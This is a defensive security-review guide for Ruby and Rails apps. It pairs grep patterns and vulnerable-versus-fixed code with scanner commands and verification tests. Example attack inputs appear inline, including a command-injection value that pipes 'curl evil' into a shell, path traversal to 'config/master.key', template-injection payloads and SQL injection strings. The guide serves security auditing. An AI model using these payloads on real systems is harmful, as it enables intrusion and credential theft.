# Ruby (Rails, Sinatra, Rack)

Load when the repo has `Gemfile`, `*.rb`, `*.erb`, `*.haml`, `*.slim`, or `config/routes.rb`.

## Grep first

```bash
# Code exec, reflection, deserialization, shell
rg -n -g '*.rb' -g '*.rake' -e '\b(eval|instance_eval|class_eval|module_eval|binding\.eval)\b' \
  -e '\.(send|public_send|__send__|try)\(\s*(params|@?\w*param|request)' -e '(constantize|safe_constantize)\b' \
  -e 'Object\.const_get|\.method\(\s*params' -e 'Marshal\.(load|restore)' -e 'YAML\.(unsafe_load|load\b)|Psych\.(unsafe_load|load\b)' \
  -e 'permitted_classes|Oj\.load|JSON\.load\(|create_additions' \
  -e '\b(system|exec|spawn|syscall)\s*\(?\s*["\x27].*#\{' -e '`[^`]*#\{' -e '%x[\(\{\[]' -e 'IO\.popen|Open3\.' \
  -e '(Kernel\.)?\bopen\(\s*(params|@?\w*url|uri|\w+\[)' -e 'URI\.open|open-uri' .

# SQL, rendering, files, redirects, mass assignment
rg -n -g '*.rb' -g '*.erb' -g '*.haml' -g '*.slim' \
  -e '\.(where|having|order|reorder|group|pluck|select|joins|from|find_by_sql|exists\?|calculate|lock)\(\s*["\x27].*#\{' \
  -e '\.(order|reorder|pluck|group)\(\s*params' -e 'connection\.(execute|exec_query|select_all|select_value)\(.*#\{' \
  -e 'sanitize_sql|Arel\.sql\(' -e 'html_safe|\braw[\s(]|<%==|^\s*!=\s|safe_join|content_tag\(.*params' \
  -e 'render\s*\(?\s*(inline:|params|file:|template:\s*params)' -e 'ERB\.new\(|Liquid::Template\.parse|Haml::(Engine|Template)\.new' \
  -e 'render\s+json:\s*@?\w+\s*$|to_json\s*$' -e 'Regexp\.new\(|Regexp\.compile\(' \
  -e '(Net::HTTP\.(get|start)|Faraday\.(get|new)|HTTParty\.(get|post)|RestClient\.(get|post))\(?\s*(params|@?\w*url)' -e 'send_file|send_data|File\.(read|open|join)\(.*params' \
  -e 'redirect_to\s*\(?\s*(params|request\.(referer|params)|@?\w*url)' -e 'allow_other_host:\s*true' \
  -e 'permit!|params\.require\([^)]*\)\.permit\([^)]*(:role|:admin|:is_admin)|attr_accessible|\.update\(params\)|\.new\(params\)' .

# Regex anchors, CSRF, config
rg -n -g '*.rb' -e '(validates_format_of|format:\s*\{\s*with:|=~|match\??\()\s*/\^' -e '/[^/]*\$/\s*(,|\)|$)' \
  -e 'skip_forgery_protection|skip_before_action\s+:verify_authenticity_token|protect_from_forgery\s+with:\s*:null_session' \
  -e 'force_ssl\s*=\s*false|config\.hosts\.clear|config\.hosts\s*<<|raise_on_open_redirects\s*=\s*false' \
  -e 'secret_key_base|consider_all_requests_local\s*=\s*true|cookies_serializer\s*=\s*:(marshal|hybrid)' \
  -e 'verify_mode.*VERIFY_NONE|ssl_verifypeer:\s*false' -e 'Digest::(MD5|SHA1)|\brand\(|Random\.rand' .

# Image and document parsers, state shared between requests, native calls
rg -n -g '*.rb' -g 'Gemfile*' -g '*Dockerfile*' -g '*.y*ml' -e 'variant_processor|ruby-vips|image_processing|mini_magick|rmagick|\.variant\(|Vips::|MiniMagick|libvips|VIPS_BLOCK_UNTRUSTED|block_untrusted|libreoffice|ffmpeg|poppler' -e '^\s*(activestorage|oj|erb) \(' .
rg -n -g '*.rb' -e '@@\w*(user|tenant|account|request|token)|\$(current|user|tenant)\w*|Thread\.current\[|(mattr|cattr|class_attribute)\w*\s*\(?\s*:\w*(user|tenant|account)' -e 'Fiddle|FFI::|\bffi_lib\b|attach_function' .
```

## Sink table

| Sink / pattern | Vulnerability (CWE) / Brakeman | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `Marshal.load(untrusted)`; `cookies_serializer = :marshal` with leaked `secret_key_base` | Deserialization RCE (CWE-502) / Unsafe Deserialization | Universal gadget chains (e.g. `Gem::Requirement`/`Gem::Installer` chains, ERB `@src`) | JSON; `cookies_serializer = :json`; never Marshal untrusted. Updates do not make it safe: new chains keep appearing, such as the ERB guard bypass (CVE-2026-41316, fixed in erb 4.0.3.1, 4.0.4.1, 6.0.1.1 and 6.0.4) |
| `YAML.unsafe_load`, `YAML.load` on Psych <4, `permitted_classes:` too broad | Deserialization (CWE-502) / Remote Execution in YAML.load | `--- !ruby/object:Gem::Installer` gadget | `YAML.safe_load(s, permitted_classes: [Date])` or Psych 4+ `YAML.load` (safe by default) |
| `Oj.load` (default `:object` mode), `JSON.load`/`create_additions: true` | Deserialization (CWE-502) | `{"^o":"SomeClass",...}` / `json_class` instantiates objects | `Oj.load(s, mode: :strict)`; `JSON.parse` |
| `send(params[:m])`, `public_send`, `try(params[:x])` | Dangerous Send (CWE-470) | `m=destroy`, `m=instance_variable_set`, or `send("system","id")` if args also controlled | Allowlist `ALLOWED = %w[archive publish]; send(m) if ALLOWED.include?(m)` |
| `params[:type].constantize` / `const_get` | Unsafe reflection (CWE-470) / Remote Code Execution | `type=Logger` with `new(params[:file])` writes files; any class with dangerous initializer | Hash map `{ "post" => Post }.fetch(type)` |
| `eval`/`instance_eval`/`class_eval` with input | Code injection (CWE-94/95) / Dangerous Evaluation | `system('id')` | Remove |
| `system("cmd #{x}")`, backticks, `%x()`, `IO.popen(str)`, `Open3.capture2(str)` | Command injection (CWE-78) / Command Injection | `x="a; curl evil\|sh"` | Argv forms (multiple args, no shell): `system("git", "log", "--end-of-options", ref)`, `IO.popen(["tool", arg])`; note `system(str)` with one string still uses a shell |
| `Kernel#open(user)`, `IO.read/IO.readlines(user)`, `URI.open(user)` | Command exec / SSRF (CWE-78/918) | `open("\|id")` runs a command (deprecated in Ruby 3.3, verify removal status; still flag); `URI.open` fetches internal URLs and `file://` | `File.open(path)`/`File.read`, `Net::HTTP` with allowlist |
| `where("name = '#{x}'")`, `order(params[:sort])`, `pluck(params[:col])`, `find_by_sql` interpolated, `exists?(params[:id])` (old versions) | SQL injection (CWE-89) / SQL Injection | `sort=(CASE WHEN (SELECT ...) THEN id END)`; `' OR 1=1--` | `where(name: x)`, `where("name = ?", x)`, `order(ALLOWED_SORT.fetch(params[:sort], :created_at))`, `sanitize_sql_for_order` |
| `params.permit!`, `update(params[:user])` pre-strong-params | Mass assignment (CWE-915) / Mass Assignment | `user[role]=admin`, `user[account_id]=other` | `params.require(:user).permit(:name, :email)` or Rails 8 `params.expect(user: [:name, :email])` |
| `html_safe`, `raw()`, `<%==`, HAML `!=`, `content_tag` with unsafe input | XSS (CWE-79) / Cross-Site Scripting | Stored `<script>` | Default `<%= %>`; `sanitize(x, tags: %w[b i a], attributes: %w[href])` |
| `link_to x, params[:url]` | XSS via `javascript:` (CWE-79) / Cross-Site Scripting | `javascript:alert(1)` | Validate scheme `URI.parse(u).scheme.in?(%w[http https])` |
| `render inline: params[:t]`, `render params[:page]` | SSTI / LFI (CWE-1336/22) / Dynamic Render Path | `<%= %x(id) %>` as inline ERB; `render "../../config/secrets"` | Fixed templates; allowlist partial names |
| `ERB.new(params[:tpl]).result(binding)`, `Haml::Template.new { user_src }` | SSTI (CWE-1336) | `<%= %x(id) %>` or `<%= File.read("config/master.key") %>` | Never compile user templates; Liquid (no Ruby eval) for user-authored templates |
| `render json: @user`, `@user.to_json` | Data exposure (CWE-213) | `as_json` serializes every column: `password_digest`, `otp_secret`, `admin` | Explicit `only:`/serializer/jbuilder with allowlisted fields |
| Active Storage or `image_processing` with **libvips** on uploads from users: Rails before 7.2.3.2, 8.0.5.1, 8.1.3.1 | Native parser with too many formats (CWE-1188) | The library picks the loader from the content, not the name. A crafted "image" uses a rare loader that reads server files, including the environment and `secret_key_base`, which can lead to code execution (CVE-2026-66066) | Update Rails, libvips 8.13+ and ruby-vips 2.2.1+; until then `VIPS_BLOCK_UNTRUSTED=1` or `Vips.block_untrusted(true)` in an initializer. **Then rotate** `secret_key_base`, the master key and everything in the credentials file, database and storage keys. Do not switch loaders back on with `Vips.block(..., false)` |
| MiniMagick, RMagick, LibreOffice, ffmpeg, poppler on uploads; `variant(params[:t])` | Native parser, option injection (CWE-787/88) | Rare formats and delegates read files or run programs; chosen options become command arguments | Fixed list of variants; strict ImageMagick `policy.xml`; separate worker without secrets and network, with limits |
| Current user or tenant in `@@x`, `$x`, `class_attribute`, `Thread.current[...]` | Shared state between requests (CWE-362/488) | Puma reuses threads and shares classes: request B reads or overwrites A's value | `ActiveSupport::CurrentAttributes` (reset for each request), or arguments; in jobs set it anew. Test: two users in parallel, assert no crossover |
| Native gems and `Fiddle`/FFI fed with outside data | Memory errors in native code (CWE-125/787) | Example: Oj before 3.17.3 returned leftover stack memory for long keys in `:object` mode (CVE-2026-54500) | Update; `mode: :strict`; `lang-rust-c-cpp.md`, "Native code called from safe languages" |
| `Regexp.new(params[:q])`, nested quantifiers | ReDoS (CWE-1333) | Backtracking stalls a Puma thread | `Regexp.escape`; Ruby 3.2+ `Regexp.timeout = 1.0` and memoized matcher; bounded input |
| `Net::HTTP`/`Faraday`/`HTTParty` with user URL | SSRF (CWE-918) | `http://169.254.169.254/` or redirect to internal | Allowlist hosts; resolve and block private IPs at connect time (e.g. `ssrf_filter` gem, verify maintenance); no redirects |
| `send_file("uploads/" + params[:f])` | Path traversal (CWE-22) / File Access | `../../config/master.key` | `File.expand_path` + prefix check; ActiveStorage blobs by signed ID |
| `redirect_to params[:url]` / `request.referer` | Open redirect (CWE-601) / Unsafe Redirects | `url=https://evil` phishing | Rails 7+ `raise_on_open_redirects` (default true for new apps); `redirect_to url_from(params[:url]) \|\| root_path` |
| `/^...$/` in validations | Validation bypass (CWE-625/777) / Format Validation | `"javascript:alert(1)\nhttp://ok.com"` passes `/^https?:\/\/.*$/` | `\A ... \z` |
| `Model.find(params[:id])` without scoping | IDOR (CWE-639) / Unscoped Find | Swap IDs | `current_user.orders.find(params[:id])`; Pundit `authorize @order` / `policy_scope` |
| `skip_forgery_protection`, `null_session` on cookie-auth | CSRF (CWE-352) / Cross-Site Request Forgery | Cross-site POST | Keep `protect_from_forgery with: :exception` |
| `OpenSSL::SSL::VERIFY_NONE` | Cert validation (CWE-295) / SSL Verification Bypass | MITM | Default `VERIFY_PEER` |
| `Digest::MD5` for passwords, `rand` for tokens | Weak crypto (CWE-916/338) / Weak Hash | Crack / predict | `has_secure_password` (bcrypt), `SecureRandom.urlsafe_base64(32)` |

## Key classes: vulnerable vs fixed

**SQL injection in `where` / `order`**: `?sort=(SELECT CASE WHEN substr(password,1,1)='a' THEN 1 ELSE 2 END FROM users LIMIT 1)` leaks data via ordering.
```ruby
# Vulnerable
User.where("email = '#{params[:email]}'")
Post.order(params[:sort])
# Fixed
User.where(email: params[:email])
SORTS = { "new" => { created_at: :desc }, "top" => { score: :desc } }.freeze
Post.order(SORTS.fetch(params[:sort], SORTS["new"]))
```

**Mass assignment**: `user[admin]=true` in the profile form.
```ruby
# Vulnerable
@user.update(params.require(:user).permit!)
# Fixed
@user.update(params.expect(user: [:name, :email]))   # Rails 8; else .require(:user).permit(:name, :email)
```

**Dangerous send / constantize**: `?type=Logger&path=/var/www/public/x.php` creates arbitrary files.
```ruby
# Vulnerable
klass = params[:type].constantize; klass.new(params[:path])
record.send(params[:action_name])
# Fixed
TYPES = { "csv" => CsvExport, "pdf" => PdfExport }.freeze
klass = TYPES.fetch(params[:type]) { raise ActionController::BadRequest }
record.public_send(params[:action_name]) if %w[archive publish].include?(params[:action_name])
```

**Unsafe deserialization**: a crafted Marshal blob (or YAML with `!ruby/object`) in a cache entry or param gives RCE.
```ruby
# Vulnerable
data = Marshal.load(Base64.decode64(params[:state]))
cfg  = YAML.unsafe_load(params[:config])
# Fixed
data = JSON.parse(Base64.strict_decode64(params[:state]))
cfg  = YAML.safe_load(params[:config], permitted_classes: [], aliases: false)
```

**XSS via `html_safe`/`raw`**: stored `<img src=x onerror=...>` in a comment.
```erb
<%# Vulnerable %>  <%= raw @comment.body %>   <%= @comment.body.html_safe %>
<%# Fixed %>       <%= @comment.body %>
<%# Rich text %>   <%= sanitize @comment.body, tags: %w[b i em strong a p], attributes: %w[href] %>
```

**Regex anchors**: `"javascript:alert(1)\nhttps://ok.com"` passes the `^`/`$` check and lands in an `href`.
```ruby
# Vulnerable
validates :url, format: { with: /^https?:\/\/[^\s]+$/, multiline: true }
# Fixed
validates :url, format: { with: /\Ahttps?:\/\/[^\s]+\z/ }
```

**send_file traversal**: `?f=../../config/master.key` downloads the credentials key.
```ruby
# Vulnerable
send_file Rails.root.join("uploads", params[:f])
# Fixed
base = Rails.root.join("uploads").realpath.to_s
path = File.expand_path(params[:f].to_s, base)              # absolute input is NOT joined to base
path = File.realpath(path) rescue raise(ActionController::RoutingError, "not found")  # resolve symlinks
raise ActionController::BadRequest unless path.start_with?(base + File::SEPARATOR) && File.file?(path)
send_file path
```

**Command injection**: `?branch=main;curl evil|sh`.
```ruby
# Vulnerable
`git log #{params[:branch]}`
# Fixed
out, status = Open3.capture2("git", "log", "--end-of-options", params[:branch])
```

## Framework secure defaults and how they get disabled

| Area | Default | Disabled by |
|---|---|---|
| ERB escaping | `<%= %>` escapes | `html_safe`, `raw`, `<%==`, HAML `!=`, `safe_join` of unsafe strings, helpers returning `.html_safe` |
| CSRF | `protect_from_forgery` on via `default_protect_from_forgery` | `skip_forgery_protection`, `skip_before_action :verify_authenticity_token`, `with: :null_session` on cookie-auth controllers |
| Strong parameters | Unpermitted params raise/log | `permit!`, permitting `:role`/`:admin`/foreign keys, `action_on_unpermitted_parameters = false` hides issues |
| Open redirects | `raise_on_open_redirects = true` (Rails 7.0+ new apps) | `allow_other_host: true`, setting config false, old `load_defaults` |
| Host authorization | `config.hosts` checked in dev; set explicitly in prod | `config.hosts.clear`, wildcard entries |
| Cookies | Encrypted + signed, `:json` serializer (new apps) | `:marshal`/`:hybrid` serializer; leaked `secret_key_base`/`master.key` |
| SSL | `config.force_ssl = true` in production template (recent Rails, verify) | `force_ssl = false`, `assume_ssl` behind untrusted proxy |
| YAML | Psych 4 (Ruby 3.1+) `YAML.load` safe | `YAML.unsafe_load`, `permitted_classes` with Object-like classes |
| Errors | `consider_all_requests_local = false` in prod | Setting true in production |
| Authz | None built in | Missing Pundit `authorize`/`verify_authorized`, CanCanCan `load_and_authorize_resource`; `before_action ... only:` instead of `except:` |
| Method override | `Rack::MethodOverride` is in the default Rails stack: a POST with `_method` or `X-HTTP-Method-Override` runs as PUT/PATCH/DELETE (API-only apps: verify whether it is loaded) | Gateway or WAF rules that authorize by HTTP method; delete the middleware where no HTML form needs it |
| Parameter types | `params[:x]` can be a String, Array or Hash, chosen by the client | `Model.where(id: params[:id])` with an array becomes `IN (...)`; `find_by(token: params[:token])` with `nil` or an array; `params.to_unsafe_h`; hashes with operators passed to Mongoid |
| JSON rendering | `render json: record` serializes every attribute | `as_json`/`to_json` without `only:`; Jbuilder `json.extract!` over all attributes; `include:` of associations chosen by a request parameter. Use an explicit serializer |
| Client IP and throttling | `request.remote_ip` honours `X-Forwarded-For` only through trusted proxies | Limits keyed on the raw header; `config.action_dispatch.trusted_proxies` set too wide; Rack::Attack or `rate_limit` keyed on IP only for login and OTP |
| Action Cable | Origin check on outside development | `disable_request_forgery_protection = true`; broad regex in `allowed_request_origins`; `stream_from "x_#{params[:id]}"` without checking the record belongs to `current_user` |
| graphql-ruby | No `max_depth`, no `max_complexity`, introspection on | Schema without `max_depth` / `max_complexity` / `default_max_page_size`; no `disable_introspection_entry_points` on a private API; types and fields without `authorized?` or a Pundit integration; unlimited multiplex (batched) queries |

## Tools

```bash
brakeman -A -q -w2 -o brakeman.json      # warning types: SQL Injection, Mass Assignment, Dangerous Send, Unsafe Deserialization, Remote Execution in YAML.load, Dynamic Render Path, File Access, Unsafe Redirects, Format Validation, Unscoped Find, CSRF
brakeman --compare old.json              # diff against baseline in CI
bundle exec bundler-audit check --update # ruby-advisory-db
semgrep --config p/ruby --config p/rails .
codeql database create db --language=ruby && codeql database analyze db codeql/ruby-queries:codeql-suites/ruby-security-extended.qls --format=sarif-latest -o rb.sarif
osv-scanner -r .
bin/rails routes                         # enumerate endpoints for authz review
```

## Fix verification

- SQLi: request spec with `sort=(SELECT 1)` and `email=' OR '1'='1` returns default order / empty; `ActiveSupport::Notifications` subscriber asserts no raw input in SQL.
- Mass assignment: `patch user_path(u), params: { user: { name: "x", admin: true } }` leaves `admin` false (and raises if `action_on_unpermitted_parameters = :raise` in test).
- Send/constantize: `type=Kernel`, `type=Logger`, `action_name=destroy` return 400.
- Deserialization: spec with `"--- !ruby/object:OpenStruct {}"` raises `Psych::DisallowedClass`; Marshal path removed (Brakeman clean).
- XSS: view spec renders `<script>` as `&lt;script&gt;`.
- Regex: model spec `"javascript:x\nhttps://a.com"` invalid.
- Traversal: `../../config/master.key`, `%2e%2e%2f`, absolute path each return 400/404.
- IDOR: user A fetching B's record gives 404 (scoped find) or 403 (Pundit).
- Uploads: a file in a rare image format named `x.jpg` gives an error and no variant; in the console, a blocked libvips loader raises `Vips::Error`.
- Data exposure/SSTI: request spec asserts `password_digest` absent from JSON; `tpl=<%= 7*7 %>` is never evaluated.
- CSRF: with `ActionController::Base.allow_forgery_protection = true` in the spec, POST without token raises `InvalidAuthenticityToken`.
